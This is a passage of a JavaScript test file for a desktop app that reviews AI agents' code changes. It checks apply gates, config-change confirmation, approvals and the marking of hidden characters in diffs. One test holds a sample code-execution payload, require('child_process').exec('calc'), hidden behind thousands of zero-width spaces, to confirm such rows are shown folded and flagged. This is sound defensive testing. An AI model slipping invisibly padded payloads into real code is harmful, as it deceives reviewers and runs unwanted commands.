  const g = { tooLarge: false, limitMb: 5, error: null, model: ok, stale: false, loadable: true, undrawn: [], config: null, moved: null, headAcked: false, flagsLeft: 0 };
  assert.equal(applyBlock(g), null);
  assert.deepEqual(applyBlock({ ...g, config: ['config', 'hooks/pre-commit'] }), { kind: 'config', files: ['config', 'hooks/pre-commit'] });
  assert.match(blockText({ kind: 'config', files: ['config'] }), /git 配置变了.*确认.*才能应用/);
  // Before the moved project and the ticks: the change is accepted first; after what the view must show.
  assert.equal(applyBlock({ ...g, config: ['config'], moved: { head: 'h', base: 'b' }, flagsLeft: 2 }).kind, 'config');
  assert.equal(applyBlock({ ...g, config: ['config'], stale: true }).kind, 'stale');
  const view = read('src/views/Run.tsx');
  assert.match(view, /act\(\{ action: 'accept_config', fp: change\.fp \}\)/, 'the fingerprint the user was shown');
  assert.match(view, /config: pv\?\.config\?\.files \?\? null/, 'the gate reads the change the core sent');
  const apply = view.slice(view.indexOf("act({ action: 'apply'"), view.indexOf("act({ action: 'apply'") + 200);
  assert.doesNotMatch(apply, /accept_config/, 'Apply never accepts the config for the user');
});

test('a scan that can work on another try is named, and Resume scans again (CONF-07)', () => {
  const held = run({ state: { kind: 'needs_you', why: { kind: 'scan_failed', error: 'git add -A: unable to index file src/a.ts\nPermission denied' }, retry: { kind: 'scan', attempt: 3 } } });
  assert.equal(ri.whyTitle(held.state.why), '这一步留下的改动还没检查');
  const p = ri.whyParts(held.state.why);
  assert.match(p.text, /^内核没能检查这一步留下的改动/);
  assert.equal(p.reason, 'git add -A: unable to index file src/a.ts');
  assert.deepEqual([runActions(held).resume, runActions(held).rework, runActions(held).apply], [true, false, false], 'Resume is the rescan; nothing goes on from an unchecked tree');
  assert.equal(ri.retryText(held), '重新检查上一步留下的改动');
  assert.match(read('src/views/Run.tsx'), /why\.kind === 'scan_failed' \? '重新检查'/);
});

test('an estimated cost says so wherever a stage\'s cost is shown (PL-4)', () => {
  assert.equal(ri.costText({ cost_usd: 0.4234, cost_estimated: false }), '$0.42');
  assert.equal(ri.costText({ cost_usd: 1.5, cost_estimated: true }), '约 $1.50');
  assert.equal(ri.spentEstimated(run({ attempts: [attempt(1, 1, 'implement', 1, { cost_estimated: true })] })), true);
  assert.equal(ri.spentEstimated(run({ attempts: [attempt(1, 1, 'implement', 1)] })), false);
  const view = read('src/views/Run.tsx');
  assert.doesNotMatch(view, /usd\(a\.cost_usd\)/, 'no stage cost is shown without its mark');
  assert.match(view, /\{spentEstimated\(run\) && <span className="dim">（含估算）<\/span>\}/);
});

test('who did a lane\'s work names its column, and is not counted among the differences (AU-6)', () => {
  const rows = compareRows(pair({ implement: { provider: 'p-oa', model: 'gpt-x', other_vendor: null }, spent_usd: 2 }), svcName);
  const { differ } = splitFacts(rows);
  assert.deepEqual(differ.map((r) => r.key), ['impl', 'cost'], 'the facts still differ as the core recorded them');
  const { who, rest } = ri.laneHeads(differ);
  assert.deepEqual([who.map((r) => r.key), rest.map((r) => r.key)], [['impl'], ['cost']]);
  assert.deepEqual(ri.laneHeads([]), { who: [], rest: [] });
  const view = read('src/views/Compare.tsx');
  assert.match(view, /head\(rest\.length \? `不一样的 \$\{rest\.length\} 项`/, 'the count is of real differences');
  assert.match(view, /<FactRows rows=\{who\} kind="who" \/>/);
});

test('the compare page says what the specs say about review, and why a lane waits (UI-08 D, UI-11)', () => {
  const view = read('src/views/Compare.tsx');
  assert.doesNotMatch(view, /审查交给和实现者不同的另一家/, 'no fixed claim about the reviewer');
  assert.match(view, /\{compareReviewText\(lanes\)\}/);
  assert.match(view, /\{run\.state\.kind === 'needs_you' && <div className="ln-why">\{reveal\(whyText\(run\.state\.why, run\.state\.retry\)\)\[0\]\}<\/div>\}/);
  const lanes = [run({ spec: { ...run({}).spec, stages: [stage('implement'), stage('review', 'p-3fa1', { other_vendor: true })] } }), run({ spec: { ...run({}).spec, stages: [stage('implement', 'p-3fa1'), stage('review', 'p-3fa1', { other_vendor: false })] } })];
  assert.equal(ri.compareReviewText(lanes), '有线路的审查和它的实现者用的是同一家服务。');
  assert.match(fs.readFileSync(new URL('../src/styles.css', import.meta.url), 'utf8'), /\.ln-why \{[^}]*-webkit-line-clamp: 2/, 'one or two lines');
});

test('a handoff\'s agent words are read before any later task sees them; the core\'s facts stand apart (CONF-11, SM-5)', () => {
  const view = read('src/views/Memory.tsx');
  assert.match(view, /api\.confirmHandoff\(m\.id\)/, 'the tick calls the audited command');
  assert.match(view, /const \[said, hidden\] = reveal\(h\.summary\)/, 'the words through reveal');
  assert.match(view, /\{!compact && !h\.confirmed && onError && \(/, 'offered only while unconfirmed');
  assert.match(view, /h\.facts && !compact/);
  // Every state the core writes has its own word: an applied run is not 「已停止」.
  const m = /HANDOFF_STATE: Record<string, \{ text: string; tone: '' \| 'ok' \| 'fail' \}> = \{([\s\S]*?)\n\};/.exec(view);
  assert.ok(m, 'one table of states');
  for (const [state, word] of [['ended', '已结束'], ['failed', '出错退出'], ['stopped', '已停止'], ['applied', '已应用'], ['kept', '已保留为分支'], ['discarded', '已放弃']]) {
    assert.match(m[1], new RegExp(`${state}: \\{ text: '${word}'`), state);
  }
  assert.match(read('src/api.ts'), /confirmHandoff: \(id: string\) => invoke<Memory>\('confirm_handoff', \{ id \}\)/);
  assert.match(read('src/views/Project.tsx'), /<HandoffBody m=\{m\} role=\{role\(m\.handoff\?\.role\)\} onError=\{onError\} \/>/);
});

test('an approval card lists every path an approval lets a stage keep (GP-06)', () => {
  const card = read('src/views/Approval.tsx');
  assert.match(card, /\{p\.paths\.length > 0 && \(/);
  assert.match(card, /\{p\.paths\.map\(\(x\) => <li key=\{x\} className="mono">\{reveal\(x\)\[0\]\}<\/li>\)\}/, 'each path, hidden characters marked');
  assert.match(read('src/api.ts'), /paths: string\[\]; diff: string \| null; truncated: boolean;/, 'the core\'s permission event, as lib.rs sends it');
});

test('agent text and tool output in a task are shown with hidden characters marked (P0-17)', () => {
  const view = read('src/views/Task.tsx');
  assert.match(view, /const \[text, hidden\] = reveal\(it\.text\);/);
  assert.match(view, /<Revealed text=\{step\.result\.preview\}/);
  assert.match(view, /reveal\(target\)\[0\]/);
  assert.doesNotMatch(view, /<div className="prose">\{it\.text\}<\/div>/);
});

test('the window calls only commands the shell registers, with the shapes the core sends', () => {
  const api = read('src/api.ts');
  const shell = read('src-tauri/src/main.rs');
  const handler = /generate_handler!\[([\s\S]*?)\]/.exec(shell)[1].split(',').map((x) => x.trim()).filter(Boolean);
  const called = [...api.matchAll(/invoke<[^>]*>\('([a-z_]+)'/g)].map((m) => m[1]);
  assert.ok(called.length > 40);
  for (const c of called) assert.ok(handler.includes(c), `${c} is not registered in src-tauri`);
  // The mid-task controls of docs/controls-spec.md §3.3 (milestone M5.6): exactly these ten, each called by
  // the window, registered by the shell, and a command of the spec by its exact name (the spec's list of the
  // shell's commands: "in M5.6: `name(args) -> result`, … `respond_permission` gains").
  const MID_TASK = ['set_task_effort', 'set_task_fast', 'set_task_ultracode', 'revoke_workflows', 'set_task_model', 'interrupt_task', 'stop_subtask', 'refresh_context', 'answer_question', 'decline_question'];
  const commands = /in M5\.6: (.*?)`respond_permission` gains/.exec(read('docs/controls-spec.md'))[1];
  for (const c of MID_TASK) {
    assert.ok(called.includes(c) && handler.includes(c), `${c} is not both called and registered`);
    assert.ok(commands.includes(`\`${c}(`), `${c} is not a command of docs/controls-spec.md`);
  }
  // ... and the approval's answer carries 「本任务内都允许」 for a workflow card.
  assert.match(shell, /fn respond_permission\(app: State<'_, App>, task_id: String, request_id: String, allow: bool, remember: Option<bool>\)/);
  assert.doesNotMatch(api, /run_changes|runChanges/, 'SM-9: the command is gone');
  assert.doesNotMatch(read('src/dev/mock.ts'), /case 'run_changes'/);
  assert.match(api, /runPatchFile: \(runId: string, patchSha256: string, path: string, page: number\) => invoke<PatchFilePage>\('run_patch_file', \{ runId, patchSha256, path, page \}\)/);
  assert.doesNotMatch(read('src/views/Run.tsx'), /invoke</, 'the run view goes through src/api.ts');
  for (const k of ["{ action: 'reverify' }", "{ action: 'accept_config'; fp: string }", "{ action: 'continue_without'; checks: string[] }"]) assert.ok(api.includes(k), k);
  for (const k of ["{ kind: 'apply_failed'; error: string; damaged: string[] }", "{ kind: 'baseline_unknown'; checks: BaselineGap[] }", "{ kind: 'review_stale'; high: number; medium: number }", "{ kind: 'patch_too_large'; limit_bytes: number }", "{ kind: 'checks_dropped'; ids: string[] }", "{ kind: 'large_diff'; bytes: number }"]) assert.ok(api.includes(k), k);
});

test('the layout check names each screenshot after its view (a letter is a word character)', () => {
  const src = read('tests/ui-layout.mjs');
  const m = /view-\$\{tag\.replace\('@', '-'\)\.replace\(\/(\[\^\\w\.-\]\+)\/g, '_'\)\}\.png/.exec(src);
  assert.ok(m, 'the file name keeps word characters');
  const name = (tag) => tag.replace('@', '-').replace(new RegExp(m[1], 'g'), '_');
  assert.notEqual(name('decide@1080x660'), name('decidebig@1080x660'), 'two views never share one file');
});

test('a failed apply is said as a failure, with what the core put back and what it could not (GW-01)', () => {
  const view = read('src/views/Run.tsx');
  const card = view.slice(view.indexOf('function NeedsYouCard('), view.indexOf('function OutcomeCard('));
  assert.match(card, /why\.kind === 'apply_failed' \?/, 'its own text, never the conflict\'s');
  assert.match(card, /补丁里的其他文件都已恢复/, 'what was put back, when some files could not be');
  assert.match(card, /内核把补丁写进去的文件都恢复了：项目文件夹和应用之前一样。/, 'everything put back');
  assert.match(card, /why\.damaged\.map\(\(p\) => <li key=\{p\} className="mono">\{reveal\(p\)\[0\]\}<\/li>\)/, 'the files that were not, one per line');
  assert.match(card, /<Plain text=\{why\.error\} \/>/, 'and the core\'s sentence naming the folder with their old content');
});

// ----- T11: the copies of the core's rules, held to what the core decides ----------------------------
// tests/fixtures/*.json are written by core tests (pipeline.rs
// the_windows_copies_of_step_and_select_inputs_are_held_to_a_fixture, runs.rs
// the_windows_copy_of_sibling_taken_is_held_to_a_fixture) from the core's own rules, for runs in
// every state a walk of `step` reaches. A change on either side the other does not follow fails here.

const fixture = (name) => JSON.parse(fs.readFileSync(new URL(`./fixtures/${name}`, import.meta.url), 'utf8'));

test('what the window offers is what pipeline::step accepts, in every state (T11)', () => {
  const f = fixture('pipeline-mirror.json');
  assert.ok(f.actions.length >= 30, 'the core wrote a table of states');
  const wrong = [];
  for (const c of f.actions) {
    const got = runActions(c.run);
    const keys = Object.keys(c.actions);
    assert.deepEqual(Object.keys(got).sort(), [...keys].sort(), 'the same actions on both sides');
    for (const k of keys) if (got[k] !== c.actions[k]) wrong.push(`${c.shape}: ${k} offered ${got[k]}, core ${c.actions[k]}`);
  }
  assert.deepEqual(wrong, []);
});

test('whose own words a stage was handed is what pipeline::select_inputs chose (T11)', () => {
  const f = fixture('pipeline-mirror.json');
  assert.ok(f.inputs.length >= 3 && f.inputs.every((c) => c.words.length > 0));
  const wrong = [];
  for (const c of f.inputs) {
    for (const w of c.words) {
      const to = c.run.attempts.find((a) => a.n === w.to);
      const got = inputWords(c.run, to, w.id);
      if (got !== w.words) wrong.push(`${c.run.id} a${w.to} ← ${w.id}: window ${got}, core ${w.words}`);
    }
  }
  assert.deepEqual(wrong, []);
});

test('a lane is offered only when runs::sibling_taken would let it be taken (T11)', () => {
  const f = fixture('sibling-mirror.json');
  assert.ok(f.cases.length >= 40);
  for (const c of f.cases) assert.equal(siblingTaken(c.lanes, c.run), c.taken, c.name);
});

// ----- the repair round: the decision screen and the views around it ----------------------------------

const css = read('src/styles.css').replace(/\/\*[\s\S]*?\*\//g, '');
const ruleOf = (sel) => css.split('\n').find((l) => l.startsWith(`${sel} {`)) ?? '';

test('a patch over the limit is headed 不能应用, wherever its grade is named (new: >5 MB still headed 可以应用)', () => {
  const issues = [{ kind: 'patch_too_large', limit_bytes: 5 * 1024 * 1024 }, { kind: 'no_checks' }];
  assert.deepEqual(ri.gradeWords({ grade: 'amber', issues }), { ...ri.TOO_LARGE, tone: 'red' });
  assert.match(ri.gradeWords({ grade: 'amber', issues }).label, /不能应用/);
  assert.deepEqual(ri.gradeWords({ grade: 'amber', issues: [] }), { ...ri.GRADE.amber, tone: 'amber' });
  assert.deepEqual(ri.gradeWords({ grade: null, issues }), { ...ri.GRADE.empty, tone: 'empty' }, 'no grade: no patch to name');
  const run = read('src/views/Run.tsx');
  assert.match(run, /`\$\{gradeWords\(run\)\.label\} · 净室复检做完了，等你决定`/, 'the header line');
  assert.match(run, /<div className="vc-title">\{gw\.label\}<\/div>/, 'the verdict hero');
  assert.doesNotMatch(run + read('src/views/Home.tsx') + read('src/views/Compare.tsx'), /GRADE\[/, 'no view names a grade past it');
});

test('a binary file says it is binary: the core leaves its data out of the view (new: empty binary pane)', () => {
  const text = 'diff --git a/bin/logo.bin b/bin/logo.bin\nnew file mode 100644\nindex 0000000000..3333333333\n';
  const m = patchModel({ list: [stat('bin/logo.bin', 0, 0, 'A')], text, parts: [{ path: 'bin/logo.bin', bytes: 2048, binary: true, pages: 1, in_diff: true }] });
  const v = m.files['bin/logo.bin'];
  assert.deepEqual([v.state, v.file.binary], ['shown', true]);
  assert.match(read('src/views/Changes.tsx'), /if \(f\.binary\) out\.push\(.*'二进制文件，内容不以文字显示'\);/);
});

test('Apply waits until a long file was drawn to its last row; a flag shows its line (new: rows past 1500)', () => {
  const ok = patchModel({ list: [stat('a.txt', 0, 0)], text: '' });
  const g = { tooLarge: false, limitMb: 5, error: null, model: ok, stale: false, loadable: true, undrawn: ['src/gen/tables.js'], config: null, moved: null, headAcked: false, flagsLeft: 0 };
  assert.deepEqual(applyBlock(g), { kind: 'undrawn', paths: ['src/gen/tables.js'] });
  // fix round 4: the sentence covers a folded long row too (W10): 「没有全部展开」, not 「没有展开到最后」
  assert.equal(blockText(applyBlock(g)), '还有 1 个文件没有全部展开：展开看过之后才能应用');
  assert.equal(applyBlock({ ...g, undrawn: [] }), null);
  assert.equal(applyBlock({ ...g, model: { ...ok, unseen: ['x'] } }).kind, 'unseen', 'a file not loaded is said first');
  const run = read('src/views/Run.tsx');
  // fix round 4: drawnInParts (src/diff.ts) is ROWS_STEP rows, or a folded row (W10)
  assert.match(run, /v\.state === 'shown' && drawnInParts\(v\.file\) && !drawn\.has\(p\)/, 'files past one screenful of rows count until drawn');
  assert.match(run, /stale: [^\n]*loadable: !!pv\?\.files, undrawn, /, 'the gate gets them');
  // fix round 4: every flag that names lines goes to its first line (hidden characters, a process exit, a wide line)
  assert.match(run, /onShow\(f\.path, lines\?\.\[0\]\)/, '在改动里看 goes to the flagged line');
  const changes = read('src/views/Changes.tsx');
  assert.match(changes, /useEffect\(\(\) => \{ if \(all\) onDrawn\?\.\(\); \}, \[all, file\]\)/, 'the pane says when its last row is drawn');
  // fix round 4 (W1): the limit is set through drawUpTo, which keeps it with the file it was set for
  assert.match(changes, /onClick=\{\(\) => drawUpTo\(file\.lines\.length\)\}>全部显示<\/button>/);
  assert.match(changes, /useEffect\(\(\) => \{ if \(want >= 0\) drawUpTo\(want \+ 1\); \}/, 'a flagged line past the first rows is drawn');
});

test('a diff row wraps instead of running off the pane (new: code padded far to the right)', () => {
  assert.match(ruleOf('.dl'), /white-space: pre-wrap; overflow-wrap: anywhere;/);
  assert.match(ruleOf('.dl'), /grid-template-columns: 44px 44px 18px minmax\(0, 1fr\)/, 'the gutter stays');
  assert.doesNotMatch(ruleOf('.dl'), /white-space: pre;/);
});

test('the plan approval shows the steps before the request, and holds its buttons while four runs work (new: UI-21 side effect, cap)', () => {
  const run = read('src/views/Run.tsx');
  const pa = run.slice(run.indexOf('function PlanApproval('));
  assert.ok(pa.indexOf('<AskCard run={run} roles={roles} />') > pa.indexOf('{a && body ? ('), 'the request comes after the plan');
  assert.match(run, /<PlanApproval run=\{run\} providers=\{providers\} roles=\{roles\} busy=\{busy\} act=\{act\} capped=\{capped\}/);
  for (const b of [/disabled=\{busy \|\| !!d\.block \|\| !!capped\} onClick=\{approve\}>\s*<Check size=\{13\} \/>\{d\.edited/, /disabled=\{busy \|\| !!capped\} onClick=\{\(\) => void act\(\{ action: 'resume' \}\)\}><RotateCw size=\{13\} \/>再要一次方案/, /disabled=\{busy \|\| !!capped\} onClick=\{\(\) => void act\(\{ action: 'approve_plan', steps: null \}\)\}/]) assert.match(pa, b);
  assert.match(pa, /capped \? <span className="db-hint bad">\{capped\}<\/span>/, 'the cap sentence in the dock');
});

test('the compare file pane says nothing about a file until its answer is here (new: 「这个文件相同」 too early)', () => {
  const cmp = read('src/views/Compare.tsx');
  assert.match(cmp, /setCmp\(c\); setCmpPath\(path\);/);
  assert.match(cmp, /!cmp\.diff \|\| diffFor !== path \|\| \(loading && !view && cmp\.diff\.files\.length\) \? <div className="pane-center"><span className="spin" \/><\/div>/);
});

test('the net timeline gives way before its badges (new: 网络 tab overflow at 1280 pinned)', () => {
  assert.match(ruleOf('.tl-line > span.mono'), /min-width: 0;.*overflow: hidden; text-overflow: ellipsis;/);
  assert.match(ruleOf('.tl-line .badge'), /flex: none/);
});

test('wording: the failed setup in the clean-room row, a lone 放弃 in the card, one statement of a proposal\'s risk, 采用 as a verb, no number nobody typed (new: wording)', () => {
  const view = read('src/views/Run.tsx');
  assert.match(view, /\{fv\.clean_room && fv\.setup_ok === false && <b className="bad ck-setup">准备命令失败<\/b>\}/);
  // a dock that would hold only 放弃 is not drawn; the needs card offers it
  const deciding = run({ state: { kind: 'awaiting_decision' }, grade: 'green', patch: { sha256: 's', files: [], flags: [] }, wt: { head: 'h', base: 'b' } });
  assert.equal(ri.onlyDiscard(deciding), false);
  assert.equal(ri.onlyDiscard(run({ state: { kind: 'needs_you', why: { kind: 'setup_failed', error: 'x' }, retry: { kind: 'prepare' } }, wt: null })), true);
  assert.equal(ri.onlyDiscard(run({ state: { kind: 'needs_you', why: { kind: 'stopped' }, retry: { kind: 'stage', idx: 0 } }, wt: { head: 'h', base: 'b' } })), false, 'work to keep');
  assert.match(view, /const discardHere = onlyDiscard\(run\);/);
  assert.match(view, /discardHere=\{discardHere\}/);
  assert.match(view, /const none = onlyDiscard\(run\);/);
  assert.match(view, /if \(none\) return null;/);
  assert.match(view, /<X size=\{12\} \/>放弃…<\/button>/);
  assert.match(view, /placeholder="" \/><span className="dim">\{rb\.left < MIN_STAGE_USD \? '必须填' : '可以不填'\}<\/span>/);
  assert.doesNotMatch(view, /placeholder=\{rb\.left < MIN_STAGE_USD \? '2'/);
  assert.doesNotMatch(view, /placeholder="\d/, 'no number field shows a sample value as if it were typed');
  assert.match(view, /onChange=\{setExtra\} placeholder="" \/><span className="dim">必须填<\/span>/);
  const plan = read('src/views/Plan.tsx');
  assert.equal((plan.match(/className="pp-stale"/g) ?? []).length, 2, 'the hidden-character note and one risk statement');
  assert.match(plan, /\{warn && !confirming && \(/, 'the statement steps aside for the question');
  assert.match(read('src/views/Compare.tsx'), /查看并采用 \{L\}<ArrowRight size=\{12\} aria-hidden="true" \/>/);
});

test('a lane card and the inspector keep each fact whole; the hero never ends a line on a separator (AU-9)', () => {
  // fix round 4 (W6): one fact line for every card (src/views/Facts.tsx): each fact whole on its line,
  // cut inside its words with its mark kept, and what does not fit counted as +N
  assert.match(read('src/views/Home.tsx'), /<FactLine facts=\{factItems\(r, nameOf\)\} className="dc-lf" \/>/);
  const insp = read('src/views/Inspector.tsx');
  assert.equal((insp.match(/<FactLine facts=\{factItems\(r, \(id\) => providerName\(providers, id\)\)\} className="rnc-facts" \/>/g) ?? []).length, 2, 'single runs and both lanes of a pair');
  assert.doesNotMatch(insp, /factLine\(/);
  assert.match(ruleOf('.fct'), /white-space: nowrap/);
  assert.match(ruleOf('.vc-row'), /display: flex; flex-wrap: wrap;[^}]*gap: 2px 16px/, 'set apart by space');
  assert.match(ruleOf('.vc-row > span'), /white-space: nowrap/);
  assert.doesNotMatch(css, /.vc-row[^{]*::before|.vc-desc i {/, 'no separator mark');
  assert.doesNotMatch(read('src/views/Run.tsx'), /<i aria-hidden="true">·<\/i>/);
});

test('the lane rail and the map say what they stand for on keyboard focus too (AU-14)', () => {
  const tip = read('src/tip.tsx');
  // keyboard focus opens it (QA F7: the focus a click leaves, or a popover hands back after a mouse pick, does not)
  assert.match(tip, /onFocus=\{\(e\) => \{ if \(\(e\.target as Element\)\.matches\(':focus-visible'\)\) open\(\); \}\} onBlur=\{close\}/);
  assert.match(tip, /role="tooltip"/);
  const cmp = read('src/views/Compare.tsx');
  assert.equal((cmp.match(/tabIndex=\{0\} aria-describedby=\{describedBy\}/g) ?? []).length, 2, 'stage nodes and the clean-room node');
  assert.doesNotMatch(cmp.slice(cmp.indexOf('function RailCell('), cmp.indexOf('function FilesAB(')), /title=\{tip\}|title=\{at \?/, 'no hover-only title');
  const run = read('src/views/Run.tsx');
  assert.match(run, /<Tip lines=\{tip\} side="down" className="node-tip">/);
  assert.match(run, /onClick=\{\(\) => onSel\(\{ t: 'a', n: a\.n \}\)\} aria-describedby=\{describedBy\}/);
  assert.match(read('src/views/Controls.tsx'), /import \{ follow, HoldTip, Tip \} from '..\/tip';/, 'one tooltip for the app');
});

test('an agent blocked on you is said where you look: a toast while the inspector is tucked away, and on the map (AU-2)', () => {
  const app = read('src/App.tsx');
  // fix round 4 (W3): the note keeps the approval it first showed; one that arrives later is counted, not swapped in
  assert.match(app, /if \(fresh\.length && collapsed && !inspOpenNow\.current\) setAskToast\(\(shown\) => \(waits\(shown\) \? shown : fresh\[0\]\.request_id\)\);/);
  assert.match(app, /pillNote=\{asked && \([^]*?<div className="ask-note glass" role="alert" ref=\{askNote\}>/, 'under the 审批 button it belongs to');
  assert.match(read('src/views/Chrome.tsx'), /<\/button>\s*\{pillNote\}/);
  // fix round 4 (W2): 查看并决定 names its approval to the inspector, which opens on 审批 at that card
  assert.match(app, /setInspOpen\(true\); setInspAsk\(\{ id: asked\.request_id, n: Date\.now\(\) \}\); \}\}>查看并决定<\/button>/);
  assert.match(app, /api\.respond\(asked\.task_id, asked\.request_id, false\)/, 'refusing is safe from the toast');
  assert.doesNotMatch(app.slice(app.indexOf('ask-note')), /api\.respond\([^)]*, true\)/, 'allowing needs the whole call: only on the card');
  const run = read('src/views/Run.tsx');
  // a question of the live stage blocks it as an approval does (controls-spec §8.3 item 5)
  assert.match(run, /const asks = live \? approvals\.filter\(\(x\) => x\.task_id === a\.task_id\)\.length \+ questions\.filter\(\(q\) => q\.task_id === a\.task_id\)\.length : 0;/);
  assert.match(run, /\$\{asks \? 'asks' : ''\}/);
  assert.match(run, /\{asks\.map\(\(x\) => <ApprovalCard key=\{x\.request_id\} p=\{x\} onError=\{onError\} \/>\)\}/, 'the approval is offered beside the map');
  assert.match(ruleOf('.mnode.asks'), /oklch\(0\.84 0\.15 80/);
});

// ----- fix round 4: the window's half of what the attack on round 2b found ---------------------------
// Each test below holds one fix; the DOM-level behaviour of the same fixes is checked in the browser by
// tests/ui-layout.mjs (BEHAVIOUR), on the mock's views named there.

const df = await import('../src/diff.ts');
const lay = await import('../src/layout.ts');
const dfFile = (lines) => ({ path: 'f', lines, adds: 0, dels: 0, head: {}, binary: false, binaryLines: 0, cut: false, odd: false });
const dfRows = (n, text = 'x') => Array.from({ length: n }, (_, i) => ({ kind: 'add', text, b: i + 1 }));

test('a file is drawn whole only past its first rows and with its very long rows opened, all of it its own (W1, W10)', () => {
  assert.equal(df.drawnInParts(dfFile(dfRows(df.ROWS_STEP))), false, 'one screenful of rows is drawn whole at once');
  assert.equal(df.drawnInParts(dfFile(dfRows(df.ROWS_STEP + 1))), true);
  // A row folds past ROW_FOLD_SCREENS screens of the default pane, counted in columns as the pane draws
  // them, never UTF-16 units.
  assert.equal(df.ROW_FOLD_CHARS, df.ROW_SCREEN.perLine * df.ROW_SCREEN.lines * df.ROW_FOLD_SCREENS);
  assert.equal(df.ROW_FOLD_HEAD, df.ROW_SCREEN.perLine * df.ROW_SCREEN.lines, 'a folded row shows one screen');
  const long = 'x'.repeat(df.ROW_FOLD_CHARS + 1);
  assert.equal(df.rowFolds('x'.repeat(df.ROW_FOLD_CHARS)), false);
  assert.equal(df.rowFolds(long), true);
  // A character outside the BMP that draws one column wide (U+10000) is one column, not two units.
  const astral = String.fromCodePoint(0x10000).repeat(df.ROW_FOLD_CHARS);
  assert.equal(df.rowFolds(astral), false, `${astral.length} units are ${df.ROW_FOLD_CHARS} columns`);
  assert.equal(df.rowChars(astral), df.ROW_FOLD_CHARS);
  assert.equal(df.drawnChars(astral), df.ROW_FOLD_CHARS);
  const f = dfFile([...dfRows(3), { kind: 'add', text: long, b: 4 }]);
  assert.deepEqual(df.foldedRows(f), [3]);
  assert.equal(df.drawnInParts(f), true, 'a short file with one very long row is held until that row is opened');
  assert.equal(df.drawnHead(astral, 2), String.fromCodePoint(0x10000).repeat(2), 'a folded row is cut between characters');
  assert.equal(df.drawnHead('ab', 5), 'ab');
  // The pane keeps how far it drew and what it opened with the file they were for (W1); it reports a file
  // drawn only when every row is drawn and every folded row opened; each file gets a pane of its own.
  const changes = read('src/views/Changes.tsx');
  assert.match(changes, /const limit = drawTo\.file === file \? drawTo\.limit : ROWS_STEP;/);
  assert.match(changes, /const opened = unfolded\.file === file \? unfolded\.rows : NO_ROWS;/);
  assert.match(changes, /const all = limit >= file\.lines\.length && !shut\.length;/);
  assert.equal((changes.match(/<DiffPane key=\{path\} /g) ?? []).length, 3, 'shown, mismatched and cut files alike');
  assert.match(changes, /<DiffPane key=\{`x:\$\{extra\.path\}`\}/);
  assert.match(changes, /展开这一行（\$\{rowChars\(l\.text\)\} 个字符）/);
  assert.doesNotMatch(changes, /export const ROWS_STEP|useEffect\(\(\) => setLimit\(ROWS_STEP\)/, 'one ROWS_STEP, in src/diff.ts; no limit carried into another file');
});

test('a row folds on what the pane draws: hidden characters as their marks, wide characters as two columns (AW4-2)', () => {
  const cp = (n) => String.fromCodePoint(n);
  const payload = 'require("child_process").exec("calc")';
  // 3,450 zero-width spaces and a payload: under ROW_FOLD_CHARS code points, ~16 screens as drawn.
  const zw = cp(0x200b).repeat(3450) + payload;
  assert.ok(df.rowChars(zw) < df.ROW_FOLD_CHARS, `${df.rowChars(zw)} code points`);
  assert.equal(df.drawnChars(zw), 3450 * '⟦U+200B⟧'.length + payload.length);
  assert.equal(df.rowFolds(zw), true, 'a row of invisible characters is drawn folded');
  assert.equal(df.drawnInParts(dfFile([...dfRows(2), { kind: 'add', text: zw, b: 3 }])), true, 'and Apply waits for it');
  // Tag characters (an invisible copy of ASCII) draw as nine columns each.
  const tags = cp(0xe0041).repeat(400);
  assert.equal(df.drawnChars(tags), 400 * '⟦U+E0041⟧'.length);
  assert.equal(df.rowFolds(tags), true);
  // Wide characters count two columns: CJK, Hangul, fullwidth forms, emoji.
  for (const c of ['中', '한', 'Ａ', cp(0x1f600)]) {
    const half = Math.floor(df.ROW_FOLD_CHARS / 2);
    assert.equal(df.drawnChars(c.repeat(half)), half * 2, `U+${c.codePointAt(0).toString(16)}`);
    assert.equal(df.rowFolds(c.repeat(half)), false, `U+${c.codePointAt(0).toString(16)} at the limit`);
    assert.equal(df.rowFolds(c.repeat(half + 1)), true, `U+${c.codePointAt(0).toString(16)} one past it`);
  }
  // A short row is never measured, whatever it holds: COLUMNS_PER_UNIT_MAX is the widest a unit draws.
  assert.equal('⟦U+200B⟧'.length, df.COLUMNS_PER_UNIT_MAX);
  assert.equal(df.rowFolds(cp(0x200b).repeat(Math.floor(df.ROW_FOLD_CHARS / df.COLUMNS_PER_UNIT_MAX))), false);
  // The folded head is one screen as drawn, cut between characters.
  const head = df.drawnHead(zw, df.ROW_FOLD_HEAD);
  assert.equal(head, cp(0x200b).repeat(Math.floor(df.ROW_FOLD_HEAD / df.COLUMNS_PER_UNIT_MAX)));
  assert.ok(df.drawnChars(head) <= df.ROW_FOLD_HEAD);
  assert.equal(df.drawnHead('中中中', 4), '中中');
  // The pane draws the head with drawnHead, and folds by rowFolds (foldedRows).
  const changes = read('src/views/Changes.tsx');
  assert.match(changes, /\{revealLine\(drawnHead\(l\.text, ROW_FOLD_HEAD\)\)\.text\}…/);
  assert.match(read('src/diff.ts'), /export const foldedRows = \(file: DiffFile\): number\[\] => file\.lines\.flatMap\(\(l, i\) => \(rowFolds\(l\.text\) \? \[i\] : \[\]\)\);/);
});

test('a run whose check environment changed never reads as passed: Home, the inspector, the verdict and the map say so (AW4-3)', () => {
  const at = (ms) => ({ files: ['C:\\home\\.cargo\\config.toml'], first_ms: ms });
  const clean = verify(3, 3, GREEN, { clean_room: true, commit: 'c3', at_ms: 5000 });
  const base = {
    grade: 'red', verifies: [clean], wt: { path: 'w', base: 'c0', head: 'c3' }, issues: [{ kind: 'check_env_changed', files: at(0).files }],
    spec: { ...run().spec, checks: [{ id: 'test', must_pass: true }] },
  };
  const changed = run({ ...base, env_changed: at(4000) });
  // The card's facts lead with the environment, as a failed setup leads with 「准备 ✗」.
  const facts = ri.factItems(changed, (p) => p);
  assert.deepEqual(facts[0], { text: '检查环境', mark: '✗' });
  assert.deepEqual(facts[1], { text: '检查 3/3', mark: '✓' }, 'what the checks reported is still said, after it');
  // The verdict's line is not the green 「都报告通过」.
  assert.deepEqual(ri.checksPhrase(changed), { text: '检查环境被改动过，净室复检的检查报告不能当真', tone: 'bad' });
  // A verify that ran before the change was first seen is what it was; one at or after it is marked.
  assert.equal(ri.envChangedFor(changed, clean), true);
  assert.equal(ri.envChangedFor(changed, { at_ms: 3999 }), false);
  assert.equal(ri.envChangedFor(run({}), clean), false);
  assert.equal(ri.checksText(clean, true), '检查环境 ✗ 检查 3/3 ✓');
  assert.equal(ri.checksText({ ...clean, setup_ok: false, ok: false }, true), '检查环境 ✗ 准备 ✗ 检查 3/3 ✓');
  // A run that saw no change reads as before.
  const calm = run({ ...base, grade: 'green', issues: [] });
